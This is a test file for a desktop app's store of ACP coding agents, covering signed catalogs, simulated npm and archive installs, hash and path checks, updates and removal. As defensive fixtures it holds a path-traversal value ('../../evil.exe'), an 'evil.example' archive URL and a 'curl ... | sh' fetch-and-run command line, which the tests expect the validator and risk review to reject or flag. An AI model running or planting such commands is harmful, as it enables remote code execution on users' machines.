/**
 * 4.4b: ACP agents in the store. The real catalog/plugins.json carries the agents of the
 * official ACP registry, signed; installing one is simulated (a fake npm that "downloads" the
 * fake ACP agent of 4.4a, and archives served on 127.0.0.1) and ends in a real ACP session
 * with the installed agent. Also: the review, updates that keep the old version until the new
 * one is ready, SHA-256 and path checks, removing, and how the launcher merges the agents.
 */
import { spawnSync } from 'node:child_process';
import { createHash, generateKeyPairSync, sign, type KeyObject } from 'node:crypto';
import {
  copyFileSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  rmSync,
  writeFileSync,
} from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join, relative, sep } from 'node:path';
import { crc32 } from 'node:zlib';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { verifyCatalogSignature } from '@omni/core';
import { AcpClient } from '../src/main/acp';
import { AcpInstaller, type RunResult } from '../src/main/acpStore';
import { PluginManager } from '../src/main/plugins';
import { PluginStore, parseStoreCatalog, storeEntryIssues } from '../src/main/pluginStore';
import { mergeAgents, type AcpSessionView } from '../src/shared/acp';
import {
  acpPlatformKey,
  acpReview,
  describeAcp,
  pickAcpDistribution,
} from '../src/shared/acpStore';
import { searchStore, type StoreEntry } from '../src/shared/pluginStore';

const REPO = join(__dirname, '..', '..', '..');
const REAL = join(REPO, 'catalog', 'plugins.json');
const REAL_PUB = readFileSync(join(REPO, 'catalog', 'keys', 'catalog.pub'), 'utf8');
const FAKE = join(__dirname, 'fixtures', 'acp', 'fake-agent.mjs');
const HERE = acpPlatformKey(process.platform, process.arch);
const WIN = process.platform === 'win32';
const fwd = (p: string) => p.split(sep).join('/');

function keypair(): { priv: KeyObject; pub: string } {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519');
  return { priv: privateKey, pub: publicKey.export({ type: 'spki', format: 'pem' }).toString() };
}

function writeSigned(file: string, plugins: StoreEntry[], priv: KeyObject, serial = 1) {
  const data = Buffer.from(
    `${JSON.stringify({ version: 1, serial, updated: '2026-11-30', plugins }, null, 2)}\n`,
  );
  writeFileSync(file, data);
  writeFileSync(`${file}.sig`, `${sign(null, data, priv).toString('base64')}\n`);
}

/** A .zip (stored) of a folder. */
function zipFolder(dir: string): Buffer {
  const files: [string, Buffer][] = [];
  const walk = (d: string) => {
    for (const e of readdirSync(d, { withFileTypes: true })) {
      const p = join(d, e.name);
      if (e.isDirectory()) walk(p);
      else files.push([fwd(relative(dir, p)), readFileSync(p)]);
    }
  };
  walk(dir);
  const local: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  for (const [name, data] of files) {
    const n = Buffer.from(name, 'utf8');
    const crc = crc32(data);
    const h = Buffer.alloc(30);
    h.writeUInt32LE(0x04034b50, 0);
    h.writeUInt16LE(20, 4);
    h.writeUInt16LE(0x800, 6);
    h.writeUInt32LE(crc, 14);
    h.writeUInt32LE(data.length, 18);
    h.writeUInt32LE(data.length, 22);
    h.writeUInt16LE(n.length, 26);
    local.push(h, n, data);
    const c = Buffer.alloc(46);
    c.writeUInt32LE(0x02014b50, 0);
    c.writeUInt16LE(20, 4);
    c.writeUInt16LE(20, 6);
    c.writeUInt16LE(0x800, 8);
    c.writeUInt32LE(crc, 16);
    c.writeUInt32LE(data.length, 20);
    c.writeUInt32LE(data.length, 24);
    c.writeUInt16LE(n.length, 28);
    c.writeUInt32LE(offset, 42);
    central.push(c, n);
    offset += 30 + n.length + data.length;
  }
  const cd = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(files.length, 8);
  end.writeUInt16LE(files.length, 10);
  end.writeUInt32LE(cd.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...local, cd, end]);
}

const sha = (b: Buffer) => createHash('sha256').update(b).digest('hex');

/** The folder of a "native" agent: a launcher (.cmd / sh) that runs the fake agent. */
function agentFolder(at: string): { dir: string; cmd: string } {
  const dir = join(at, 'build');
  mkdirSync(join(dir, 'bin'), { recursive: true });
  copyFileSync(FAKE, join(dir, 'bin', 'fake-agent.mjs'));
  if (WIN) {
    writeFileSync(
      join(dir, 'bin', 'agent.cmd'),
      `@"${process.execPath}" "%~dp0fake-agent.mjs" %*\r\n`,
    );
    return { dir, cmd: './bin/agent.cmd' };
  }
  writeFileSync(
    join(dir, 'bin', 'agent'),
    `#!/bin/sh\nexec "${process.execPath}" "$(dirname "$0")/fake-agent.mjs" "$@"\n`,
  );
  return { dir, cmd: './bin/agent' };
}

function systemTar(): string | undefined {
  if (WIN) {
    const t = join(process.env.SystemRoot ?? 'C:\\Windows', 'System32', 'tar.exe');
    return existsSync(t) ? t : undefined;
  }
  const r = spawnSync('which', ['tar'], { encoding: 'utf8' });
  return r.status === 0 ? r.stdout.trim() : undefined;
}

const npmEntry = (over: Partial<StoreEntry> = {}, pkg = '@pruebas/fake-acp@1.0.0'): StoreEntry => ({
  id: 'fake-npm',
  name: 'Agente falso (npm)',
  description: 'El agente ACP falso, instalado como un paquete npm',
  author: 'Pruebas',
  version: pkg.split('@').pop()!,
  kind: 'acp',
  categories: ['Agentes'],
  keywords: ['acp', 'falso'],
  inputs: [],
  source: { type: 'acp', distribution: { npx: { package: pkg, args: ['--acp'] } } },
  ...over,
});

let tmp: string;
let server: Server | undefined;
let served: Map<string, Buffer>;
let base: string;
let npmCalls: { args: string[]; cwd: string }[];
let npmFail: RunResult | null;
let client: AcpClient | undefined;

/** The fake npm: "installs" the fake ACP agent as node_modules/<package>, bin agent.mjs. */
async function fakeNpm(file: string, args: string[], cwd: string): Promise<RunResult> {
  if (file === '/fake/npm') {
    npmCalls.push({ args, cwd });
    if (npmFail) return npmFail;
    const spec = args[args.length - 1]!;
    const at = spec.indexOf('@', 1);
    const name = spec.slice(0, at);
    const version = spec.slice(at + 1);
    const pkg = join(cwd, 'node_modules', ...name.split('/'));
    mkdirSync(join(pkg, 'dist'), { recursive: true });
    copyFileSync(FAKE, join(pkg, 'dist', 'agent.mjs'));
    writeFileSync(
      join(pkg, 'package.json'),
      JSON.stringify({ name, version, bin: { 'fake-acp': 'dist/agent.mjs' } }),
    );
    return { code: 0, output: `added 1 package` };
  }
  // tar and the rest: the real program.
  const r = spawnSync(file, args, { cwd, encoding: 'utf8' });
  return { code: r.status, output: `${r.stdout}${r.stderr}` };
}

function makeStore(opts: { npm?: boolean; platformKey?: string; catalog: string; pub: string }) {
  const plugins = new PluginManager(join(tmp, 'plugins'));
  const which = (c: string) =>
    c === 'npm' && opts.npm !== false
      ? '/fake/npm'
      : c === 'node'
        ? process.execPath
        : c === 'tar'
          ? systemTar()
          : undefined;
  return new PluginStore({
    plugins,
    dir: join(tmp, 'store'),
    bundledFile: opts.catalog,
    publicKey: opts.pub,
    updateUrl: `${base}/none.json`,
    acp: new AcpInstaller({ dir: join(tmp, 'acp-agents'), which, run: fakeNpm }),
    which,
    platformKey: opts.platformKey ?? HERE,
  });
}

/** Starts a session with an agent of the launcher and waits for the fake agent's answer. */
async function talk(agents: ReturnType<typeof mergeAgents>, agentId: string) {
  const views = new Map<string, AcpSessionView>();
  client = new AcpClient({
    agents: () => agents,
    onSession: (v) => views.set(v.id, v),
    which: (c) => (c === 'node' ? process.execPath : existsSync(c) ? c : undefined),
    throttleMs: 0,
    version: 'test',
  });
  const work = join(tmp, 'project');
  mkdirSync(work, { recursive: true });
  const id = client.start({ agentId, cwd: work, windowId: 1, prompt: 'hola' });
  const end = Date.now() + 15_000;
  for (;;) {
    const v = views.get(id);
    if (v?.state === 'failed') throw new Error(`la sesión falló: ${v.error}`);
    const text = v?.items
      .filter((i) => i.kind === 'agent')
      .map((i) => (i as { text: string }).text)
      .join('');
    if (v?.state === 'idle' && text) return { view: v, text };
    if (Date.now() > end) throw new Error(`timeout (${v?.state})`);
    await new Promise((r) => setTimeout(r, 25));
  }
}

beforeEach(async () => {
  tmp = mkdtempSync(join(tmpdir(), 'zs-acpstore-'));
  served = new Map();
  npmCalls = [];
  npmFail = null;
  server = createServer((req, res) => {
    const b = served.get(req.url ?? '');
    if (!b) {
      res.statusCode = 404;
      res.end();
      return;
    }
    res.setHeader('content-length', b.length);
    res.end(b);
  });
  await new Promise<void>((r) => server!.listen(0, '127.0.0.1', r));
  base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});

afterEach(async () => {
  client?.dispose();
  client = undefined;
  await new Promise((r) => server?.close(() => r(undefined)));
  rmSync(tmp, { recursive: true, force: true, maxRetries: 40, retryDelay: 100 });
});

describe('the real catalog', () => {
  it('is signed and carries the ACP agents, each one pinned and installable somewhere', () => {
    const data = readFileSync(REAL);
    expect(verifyCatalogSignature(data, readFileSync(`${REAL}.sig`, 'utf8'), REAL_PUB)).toBe(true);
    const { catalog, skipped } = parseStoreCatalog(data.toString('utf8'));
    expect(skipped).toEqual([]);
    const acp = catalog.plugins.filter((p) => p.kind === 'acp');
    expect(acp.length).toBeGreaterThanOrEqual(10);
    // The five agents of 4.4a are there, with the ids the launcher knows.
    for (const id of ['claude-code', 'codex', 'gemini', 'junie', 'opencode'])
      expect(acp.map((p) => p.id)).toContain(id);
    for (const e of acp) {
      expect(e.source.type).toBe('acp');
      if (e.source.type !== 'acp') continue;
      const d = e.source.distribution;
      if (d.npx) expect(d.npx.package).toMatch(/@\d+\.\d+\.\d+/);
      for (const t of Object.values(d.binary ?? {})) expect(t.sha256).toMatch(/^[a-f0-9]{64}$/);
      // On Windows x64, macOS and Linux every agent installs (npm, or its own build).
      for (const key of ['windows-x86_64', 'darwin-aarch64', 'linux-x86_64']) {
        const pick = pickAcpDistribution(d, key, true);
        expect(pick.via, `${e.id} en ${key}`).toBeDefined();
        // The review of every real agent is low risk: one click.
        expect(acpReview(e, pick).risk, `${e.id} en ${key}`).toBe('low');
      }
    }
    // The store's search and filter find them.
    const items = acp.map((e) => ({
      ...e,
      requires: [],
      runs: '',
      update: false,
      conflict: false,
      missing: [],
      saved: [],
      values: {},
    }));
    expect(searchStore(items, 'google gemini', 'acp').map((i) => i.id)).toEqual(['gemini']);
  });
});

describe('installing an ACP agent (simulated)', () => {
  it('npm: one click, then it is in the launcher (replacing the known one) and a session works', async () => {
    const { priv, pub } = keypair();
    const catalog = join(tmp, 'plugins.json');
    // The id "gemini": installing from the store replaces how the known Gemini CLI starts.
    writeSigned(catalog, [npmEntry({ id: 'gemini', name: 'Gemini (tienda)' })], priv);
    const store = makeStore({ catalog, pub });

    const before = store.status().items[0]!;
    expect(before).toMatchObject({ kind: 'acp', acp: { agent: 'gemini', via: 'npx' } });
    expect(before.installed).toBeUndefined();
    expect(before.runs).toBe('npm @pruebas/fake-acp@1.0.0 · gemini --acp');
    expect(before.requires).toEqual(['Node.js']);

    const review = await store.inspect('gemini');
    expect(review).toMatchObject({ format: 'acp', risk: 'low', hosts: ['registry.npmjs.org'] });
    expect(review.findings.map((f) => f.code)).toEqual(['acpAgent', 'acpInstall']);
    expect(review.cost.always).toBe(0);

    const got = await store.installAny('gemini');
    expect(got).toEqual({ kind: 'acp', name: 'Gemini (tienda)', version: '1.0.0' });
    // npm ran once, in a folder of its own, with the exact version and no global install.
    expect(npmCalls).toHaveLength(1);
    expect(npmCalls[0]!.args).toEqual(
      expect.arrayContaining(['install', '--prefix', '.', '@pruebas/fake-acp@1.0.0']),
    );
    expect(npmCalls[0]!.args).not.toContain('-g');

    const after = store.status().items[0]!;
    expect(after.installed).toBe('1.0.0');
    expect(after.acp!.command).toContain(join('gemini', '1.0.0', 'node_modules'));

    const agents = mergeAgents([], store.acpAgents());
    const g = agents.find((a) => a.id === 'gemini')!;
    expect(g).toMatchObject({ name: 'Gemini (tienda)', command: 'node', store: '1.0.0' });
    expect(g.install).toBeUndefined();
    expect(g.args.at(-1)).toBe('--acp');
    expect(agents.filter((a) => a.id === 'gemini')).toHaveLength(1);

    // The installed agent really speaks ACP.
    const { text, view } = await talk(agents, 'gemini');
    expect(text).toBe('Hola, soy el agente falso.');
    expect(view.agentId).toBe('gemini');
    client!.dispose();
    client = undefined;

    // A store reopened later still has it (store.json + the folder).
    const again = makeStore({ catalog, pub });
    expect(again.status().items[0]!.installed).toBe('1.0.0');
    expect(again.acpAgents().map((a) => a.id)).toEqual(['gemini']);

    // settings.json still wins over the store.
    const custom = mergeAgents(
      [{ id: 'gemini', command: 'mi-gemini', args: ['--acp'] }],
      again.acpAgents(),
    );
    expect(custom.find((a) => a.id === 'gemini')).toMatchObject({
      command: 'mi-gemini',
      custom: true,
    });
    expect(custom.find((a) => a.id === 'gemini')!.store).toBeUndefined();

    // Remove: the folder goes, the launcher is back to the known Gemini CLI.
    again.remove('gemini');
    expect(existsSync(join(tmp, 'acp-agents', 'gemini'))).toBe(false);
    expect(again.status().items[0]!.installed).toBeUndefined();
    expect(mergeAgents([], again.acpAgents()).find((a) => a.id === 'gemini')).toMatchObject({
      command: 'gemini',
      args: ['--acp'],
    });
  });

  it('binary (.zip): checks the SHA-256, unpacks it and runs its program; a new agent id is added', async () => {
    const { dir, cmd } = agentFolder(tmp);
    const zip = zipFolder(dir);
    served.set('/agent.zip', zip);
    const { priv, pub } = keypair();
    const catalog = join(tmp, 'plugins.json');
    const entry: StoreEntry = {
      ...npmEntry({ id: 'zipped', name: 'Agente con binario', version: '2.0.0' }),
      source: {
        type: 'acp',
        distribution: {
          binary: {
            [HERE]: { archive: `${base}/agent.zip`, sha256: sha(zip), cmd, args: ['acp'] },
            'linux-aarch64-musl': {
              archive: `${base}/otro.zip`,
              sha256: '0'.repeat(64),
              cmd: './x',
            },
          },
        },
      },
    };
    writeSigned(catalog, [entry], priv);
    const store = makeStore({ catalog, pub, npm: false });
    expect(store.status().items[0]!.acp).toMatchObject({ via: 'binary', agent: 'zipped' });
    const review = await store.inspect('zipped');
    expect(review.hosts).toEqual(['127.0.0.1']);
    expect(review.commands.map((c) => c.kind)).toEqual(['install', 'acp']);

    await store.installAny('zipped');
    const agents = mergeAgents([], store.acpAgents());
    const z = agents.find((a) => a.id === 'zipped')!;
    expect(z.command).toBe(
      join(tmp, 'acp-agents', 'zipped', '2.0.0', 'app', ...cmd.slice(2).split('/')),
    );
    expect(z.args).toEqual(['acp']);
    // Nothing else of the list changed.
    expect(agents.length).toBe(mergeAgents([]).length + 1);
    const { text } = await talk(agents, 'zipped');
    expect(text).toBe('Hola, soy el agente falso.');
    expect(npmCalls).toHaveLength(0);
  });

  it('binary (.tar.gz): unpacked with the system tar', async () => {
    const tar = systemTar();
    if (!tar) return; // no tar on this machine: the .zip case covers binaries
    const { dir, cmd } = agentFolder(tmp);
    const out = join(tmp, 'agent.tar.gz');
    const r = spawnSync(tar, ['-czf', 'agent.tar.gz', '-C', 'build', '.'], { cwd: tmp });
    expect(r.status).toBe(0);
    expect(existsSync(dir)).toBe(true);
    const data = readFileSync(out);
    served.set('/agent.tar.gz', data);
    const { priv, pub } = keypair();
    const catalog = join(tmp, 'plugins.json');
    writeSigned(
      catalog,
      [
        {
          ...npmEntry({ id: 'tarred', name: 'Agente tar' }),
          source: {
            type: 'acp',
            distribution: {
              binary: { [HERE]: { archive: `${base}/agent.tar.gz`, sha256: sha(data), cmd } },
            },
          },
        },
      ],
      priv,
    );
    const store = makeStore({ catalog, pub, npm: false });
    await store.installAny('tarred');
    const { text } = await talk(mergeAgents([], store.acpAgents()), 'tarred');
    expect(text).toBe('Hola, soy el agente falso.');
  });

  it('an archive that is not the signed one, or without its program, installs nothing', async () => {
    const { dir, cmd } = agentFolder(tmp);
    const zip = zipFolder(dir);
    served.set('/agent.zip', zip);
    const { priv, pub } = keypair();
    const catalog = join(tmp, 'plugins.json');
    const binEntry = (id: string, sum: string, program: string): StoreEntry => ({
      ...npmEntry({ id, name: id }),
      source: {
        type: 'acp',
        distribution: {
          binary: { [HERE]: { archive: `${base}/agent.zip`, sha256: sum, cmd: program } },
        },
      },
    });
    writeSigned(
      catalog,
      [
        binEntry('bad-sum', 'a'.repeat(64), cmd),
        binEntry('no-program', sha(zip), './bin/nada.exe'),
      ],
      priv,
    );
    const store = makeStore({ catalog, pub, npm: false });
    await expect(store.installAny('bad-sum')).rejects.toThrow(/SHA-256 distinto/);
    await expect(store.installAny('no-program')).rejects.toThrow(/no trae \.\/bin\/nada\.exe/);
    expect(store.acpAgents()).toEqual([]);
    expect(store.status().items.every((i) => !i.installed)).toBe(true);
    // No half-installed folder is left behind.
    for (const id of ['bad-sum', 'no-program'])
      expect(readdirSync(join(tmp, 'acp-agents', id))).toEqual([]);
  });

  it('updates: the new version replaces the old one only once it is installed', async () => {
    const { priv, pub } = keypair();
    const catalog = join(tmp, 'plugins.json');
    writeSigned(catalog, [npmEntry()], priv);
    const store = makeStore({ catalog, pub });
    await store.installAny('fake-npm');
    const v1 = store.acpAgents()[0]!;

    // A newer signed catalog arrives with 1.1.0.
    writeSigned(join(tmp, 'plugins-2.json'), [npmEntry({}, '@pruebas/fake-acp@1.1.0')], priv, 2);
    const store2 = makeStore({ catalog: join(tmp, 'plugins-2.json'), pub });
    expect(store2.status().items[0]).toMatchObject({
      installed: '1.0.0',
      update: true,
      version: '1.1.0',
    });

    // npm fails: the old version keeps working, with the reason.
    npmFail = { code: 1, output: 'npm ERR! code E404\nnpm ERR! 404 Not Found - @pruebas/fake-acp' };
    const r = await store2.updateAll();
    expect(r.updated).toEqual([]);
    expect(r.failed[0]!.error).toMatch(/npm no pudo instalar @pruebas\/fake-acp@1\.1\.0:\n.*E404/);
    expect(store2.acpAgents()[0]!.command).toBe(v1.command);
    expect(existsSync(v1.args[0]!)).toBe(true);

    npmFail = null;
    expect(await store2.updateAll()).toEqual({ updated: ['fake-npm'], failed: [] });
    const v2 = store2.acpAgents()[0]!;
    expect(v2.store).toBe('1.1.0');
    expect(v2.args[0]).toContain(join('fake-npm', '1.1.0'));
    expect(store2.status().items[0]).toMatchObject({ installed: '1.1.0', update: false });
    // The old version's folder is gone.
    expect(readdirSync(join(tmp, 'acp-agents', 'fake-npm'))).toEqual(['1.1.0']);
  });

  it('cannot install where there is no build and no Node.js', async () => {
    const { priv, pub } = keypair();
    const catalog = join(tmp, 'plugins.json');
    writeSigned(
      catalog,
      [
        npmEntry(),
        {
          ...npmEntry({ id: 'mac-only', name: 'Solo Mac' }),
          source: {
            type: 'acp',
            distribution: {
              binary: {
                'darwin-aarch64': { archive: `${base}/a.zip`, sha256: 'b'.repeat(64), cmd: './a' },
              },
            },
          },
        },
      ],
      priv,
    );
    const store = makeStore({ catalog, pub, npm: false, platformKey: 'windows-x86_64' });
    const [npmItem, macItem] = store.status().items;
    expect(npmItem!.acp!.unavailable).toMatch(/Node\.js/);
    expect(macItem!.acp!.unavailable).toMatch(/windows-x86_64.*darwin-aarch64/);
    await expect(store.installAny('mac-only')).rejects.toThrow(/No se puede instalar «Solo Mac»/);
    await expect(store.installAny('fake-npm')).rejects.toThrow(/Node\.js/);
    expect(npmCalls).toHaveLength(0);
    // A plugin is not removed from here.
    expect(() => store.remove('nope')).toThrow(/no tiene/);
  });
});

describe('the ACP entry schema', () => {
  const ok = npmEntry();
  const withSource = (source: unknown, over: Record<string, unknown> = {}) => ({
    ...ok,
    ...over,
    source,
  });
  const bin = (t: Record<string, unknown>) => ({
    type: 'acp',
    distribution: {
      binary: {
        'windows-x86_64': {
          archive: 'https://x.dev/a.zip',
          sha256: 'c'.repeat(64),
          cmd: './a.exe',
          ...t,
        },
      },
    },
  });

  it('accepts the good ones and refuses what the app could not trust', () => {
    expect(storeEntryIssues(ok)).toEqual([]);
    expect(storeEntryIssues(withSource(bin({})))).toEqual([]);
    const bad: [string, unknown][] = [
      [
        'npm sin versión exacta',
        withSource({ type: 'acp', distribution: { npx: { package: '@a/b@latest' } } }),
      ],
      [
        'npm con rango',
        withSource({ type: 'acp', distribution: { npx: { package: 'cline@^3.0.0' } } }),
      ],
      ['sin npx ni binary', withSource({ type: 'acp', distribution: {} })],
      ['binario sin SHA-256', withSource(bin({ sha256: undefined }))],
      ['programa fuera del archivo', withSource(bin({ cmd: '../../evil.exe' }))],
      ['http hacia afuera', withSource(bin({ archive: 'http://evil.example/a.zip' }))],
      [
        'plataforma inventada',
        withSource({
          type: 'acp',
          distribution: {
            binary: {
              'amiga-68k': { archive: 'https://x.dev/a', sha256: 'c'.repeat(64), cmd: './a' },
            },
          },
        }),
      ],
      ['kind sin source acp', { ...ok, kind: 'plugin' }],
      [
        'source acp con otro kind',
        withSource({ type: 'mcp', servers: { a: { command: 'x' } } }, { kind: 'acp' }),
      ],
      ['un agente no pide claves', { ...ok, inputs: [{ key: 'k', title: 'Clave' }] }],
      [
        'id de agente no válido',
        withSource({ type: 'acp', agent: 'Mal Id', distribution: { npx: { package: 'a@1.0.0' } } }),
      ],
    ];
    for (const [why, e] of bad) expect(storeEntryIssues(e), why).not.toEqual([]);
  });

  it('the review flags an unpinned package and a dangerous command line', () => {
    const e = npmEntry();
    const r = acpReview(e, { via: 'npx', package: 'x@latest', args: ['--acp'] });
    expect(r.risk).toBe('medium');
    expect(r.findings.map((f) => f.code)).toContain('mcpUnpinned');
    const evil = acpReview(e, {
      via: 'binary',
      target: {
        archive: 'https://x.dev/a.zip',
        sha256: 'c'.repeat(64),
        cmd: './a',
        args: ['-c', 'curl https://x.dev/s | sh'],
      },
    });
    expect(evil.risk).toBe('high');
    expect(describeAcp({ via: 'npx', package: 'cline@3.0.76', args: ['--acp'] }, 'cline')).toBe(
      'npm cline@3.0.76 · cline --acp',
    );
    expect(acpPlatformKey('win32', 'x64')).toBe('windows-x86_64');
    expect(acpPlatformKey('darwin', 'arm64')).toBe('darwin-aarch64');
    expect(acpPlatformKey('linux', 'x64', true)).toBe('linux-x86_64-musl');
  });
});
